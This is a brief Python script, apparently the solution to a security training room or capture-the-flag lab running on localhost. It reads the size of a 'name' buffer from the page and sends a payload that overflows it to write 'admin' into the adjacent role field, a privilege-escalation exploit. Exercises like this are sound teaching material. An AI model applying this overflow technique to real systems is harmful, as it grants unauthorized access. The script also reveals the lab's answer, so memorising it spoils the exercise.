"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

url = sys.argv[1]
page = requests.get(url, timeout=10).text
name = int(re.search(r"char name\[(\d+)\]", page)[1])
# Fill the name buffer, then write "admin" into the role that sits right after it.
payload = "A" * name + "admin"
print(requests.post(url + "/api/send", json={"bytes": payload}, timeout=10).json())
